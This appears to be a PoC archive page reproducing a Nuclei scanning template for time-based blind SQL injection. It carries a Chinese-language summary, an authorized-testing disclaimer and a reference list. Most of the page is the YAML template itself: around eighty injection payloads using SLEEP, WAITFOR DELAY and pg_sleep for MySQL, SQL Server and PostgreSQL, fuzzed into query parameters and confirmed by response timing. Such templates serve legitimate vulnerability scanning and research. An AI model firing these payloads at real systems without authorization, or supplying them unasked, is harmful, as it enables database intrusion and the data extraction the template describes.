---
title: 'time-based-sqli: Time-Based Blind SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: time based sqli
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/sqli/time-based-sqli.yaml
biupoc_url: https://poc.biu.life/ti/ZNC11APHu9ejSseyhsXVXoBYLgvbaZGier-Jy1Jyyl-m2-zAwPbAm2EEy6Wda63IqzlBxNysUFYYBOBe43Z1x1rj
references:
- https://owasp.org/www-community/attacks/Blind_SQL_Injection
- https://medium.com/@vikramroot/exploiting-time-based-sql-injections-data-exfiltration-791aa7f0ae87
- https://github.com/Sourabh-Sahu/SQL-Injection/blob/main/Time-based-Blind-SQL-Injection.md
- https://portswigger.net/web-security/sql-injection/blind/lab-time-delays
- https://www.acunetix.com/websitesecurity/sql-injection2/
- https://blog.qualys.com/product-tech/2023/02/09/blind-sql-injection-content-based-time-based-approaches
- https://www.hackmosphere.fr/en/how-to-obtain-a-time-based-blind-sql-injection-and-automate-by-modifying-sqlmap/
- https://medium.com/@sg366330/exploiting-time-based-blind-sql-injection-in-oracle-ac1c6614c268
- https://dev.to/onyxwizard/exploiting-blind-sql-injection-by-triggering-time-delays-p4f
- https://portswigger.net/web-security/sql-injection/blind
- https://beaglesecurity.com/blog/vulnerability/time-based-blind-sql-injection.html
- https://infosecwriteups.com/day-14-blind-sql-injection-with-time-delays-zero-to-hero-time-based-blind-sql-injection-ed80f1ce7b0d
- https://www.sqlinjection.net/time-based/
- https://pentesterlab.com/glossary/time-based-blind-sql-injection
- https://bmacharia.com/blog/exploiting-blind-sql-injection
---

# time-based-sqli: Time-Based Blind SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZNC11APHu9ejSseyhsXVXoBYLgvbaZGier-Jy1Jyyl-m2-zAwPbAm2EEy6Wda63IqzlBxNysUFYYBOBe43Z1x1rj) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：time based sqli
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Sends time-delay SQL payloads and measures response latency to confirm blind injection in various database engines, enabling data extraction without direct error messages.

## PoC

```yaml
id: time-based-sqli

info:
  name: Time-Based Blind SQL Injection
  author: 0xKayala,Jaenact
  severity: critical
  description: |
    Sends time-delay SQL payloads and measures response latency to confirm blind injection in various database engines, enabling data extraction without direct error messages.
  tags: time-based-sqli,sqli,dast,blind,vuln

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: dsl
        dsl:
          - "duration<=7"
        internal: true

  - raw:
      - |
        @timeout: 20s
        GET / HTTP/1.1
        Host: {{Hostname}}

    payloads:
      injection:
        # MySQL / MariaDB
        - "(SELECT(0)FROM(SELECT(SLEEP(7)))a)"
        - "'XOR(SELECT(0)FROM(SELECT(SLEEP(7)))a)XOR'Z"
        - "' AND (SELECT 4800 FROM (SELECT(SLEEP(7)))HoBG)--"
        - "if(now()=sysdate(),SLEEP(7),0)"
        - "'XOR(if(now()=sysdate(),SLEEP(7),0))XOR'Z"
        - "'XOR(SELECT CASE WHEN(1234=1234) THEN SLEEP(7) ELSE 0 END)XOR'Z"
        - "sleep(7)#"
        - "1 or sleep(7)#"
        - "\" or sleep(7)#"
        - "' or sleep(7)#"
        - "\" or sleep(7)=\""
        - "' or sleep(7)='"
        - "1) or sleep(7)#"
        - "\") or sleep(7)=\""
        - "') or sleep(7)='"
        - "1)) or sleep(7)#"
        - "\")) or sleep(7)=\""
        - "')) or sleep(7)='"
        - "AND (SELECT * FROM (SELECT(SLEEP(7)))bAKL) AND 'vRxe'='vRxe"
        - "AND (SELECT * FROM (SELECT(SLEEP(7)))YjoC) AND '%'='"
        - "AND (SELECT * FROM (SELECT(SLEEP(7)))nQIP)"
        - "AND (SELECT * FROM (SELECT(SLEEP(7)))nQIP)--"
        - "AND (SELECT * FROM (SELECT(SLEEP(7)))nQIP)#"
        - "SLEEP(7)#"
        - "SLEEP(7)--"
        - "SLEEP(7)=\""
        - "SLEEP(7)='"
        - "or SLEEP(7)"
        - "or SLEEP(7)#"
        - "or SLEEP(7)--"
        - "or SLEEP(7)=\""
        - "or SLEEP(7)='"
        - "AnD SLEEP(7)"
        - "AnD SLEEP(7)--"
        - "AnD SLEEP(7)#"
        - "&&SLEEP(7)"
        - "&&SLEEP(7)--"
        - "&&SLEEP(7)#"
        - "' AnD SLEEP(7) ANd '1"
        - "'&&SLEEP(7)&&'1"
        - "ORDER BY SLEEP(7)"
        - "ORDER BY SLEEP(7)--"
        - "ORDER BY SLEEP(7)#"
        - "(SELECT * FROM (SELECT(SLEEP(7)))ecMj)"
        - "(SELECT * FROM (SELECT(SLEEP(7)))ecMj)#"
        - "(SELECT * FROM (SELECT(SLEEP(7)))ecMj)--"
        - "+ SLEEP(7) + '"
        - "SLEEP(7)/*' or SLEEP(7) or '\" or SLEEP(7) or \"*/"

        # SQL Server
        - ";waitfor delay '0:0:7'--"
        - ");waitfor delay '0:0:7'--"
        - "';waitfor delay '0:0:7'--"
        - "\";waitfor delay '0:0:7'--"
        - "');waitfor delay '0:0:7'--"
        - "\");waitfor delay '0:0:7'--"
        - "));waitfor delay '0:0:7'--"
        - "'));waitfor delay '0:0:7'--"
        - "\"));waitfor delay '0:0:7'--"
        - "waitfor delay '00:00:07'"
        - "waitfor delay '00:00:07'--"
        - "waitfor delay '00:00:07'#"

        # PostgreSQL
        - "pg_sleep(7)--"
        - "1 or pg_sleep(7)--"
        - "\" or pg_sleep(7)--"
        - "' or pg_sleep(7)--"
        - "1) or pg_sleep(7)--"
        - "\") or pg_sleep(7)--"
        - "') or pg_sleep(7)--"
        - "1)) or pg_sleep(7)--"
        - "\")) or pg_sleep(7)--"
        - "')) or pg_sleep(7)--"
        - "pg_SLEEP(7)"
        - "pg_SLEEP(7)--"
        - "pg_SLEEP(7)#"
        - "or pg_SLEEP(7)"
        - "or pg_SLEEP(7)--"
        - "or pg_SLEEP(7)#"

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{injection}}"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - "duration>=7 && duration <=16"
# digest: 4b0a00483046022100f81a7af56429232ba4c582bc7ec7a8f6259d3220126dce0bf15189a7cc0a4a30022100b39ba449c1f3d3230700db35466858af68993bd8c9630b50225a77e5e2ca8b6e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_time-based-sqli-time-based-blind-sql-injection.yaml`](../../pocs/2025/2025_time-based-sqli-time-based-blind-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/sqli/time-based-sqli.yaml
- https://owasp.org/www-community/attacks/Blind_SQL_Injection
- https://medium.com/@vikramroot/exploiting-time-based-sql-injections-data-exfiltration-791aa7f0ae87
- https://github.com/Sourabh-Sahu/SQL-Injection/blob/main/Time-based-Blind-SQL-Injection.md
- https://portswigger.net/web-security/sql-injection/blind/lab-time-delays
- https://www.acunetix.com/websitesecurity/sql-injection2/
- https://blog.qualys.com/product-tech/2023/02/09/blind-sql-injection-content-based-time-based-approaches
- https://www.hackmosphere.fr/en/how-to-obtain-a-time-based-blind-sql-injection-and-automate-by-modifying-sqlmap/
- https://medium.com/@sg366330/exploiting-time-based-blind-sql-injection-in-oracle-ac1c6614c268
- https://dev.to/onyxwizard/exploiting-blind-sql-injection-by-triggering-time-delays-p4f
- https://portswigger.net/web-security/sql-injection/blind
- https://beaglesecurity.com/blog/vulnerability/time-based-blind-sql-injection.html
- https://infosecwriteups.com/day-14-blind-sql-injection-with-time-delays-zero-to-hero-time-based-blind-sql-injection-ed80f1ce7b0d
- https://www.sqlinjection.net/time-based/
- https://pentesterlab.com/glossary/time-based-blind-sql-injection
- https://bmacharia.com/blog/exploiting-blind-sql-injection
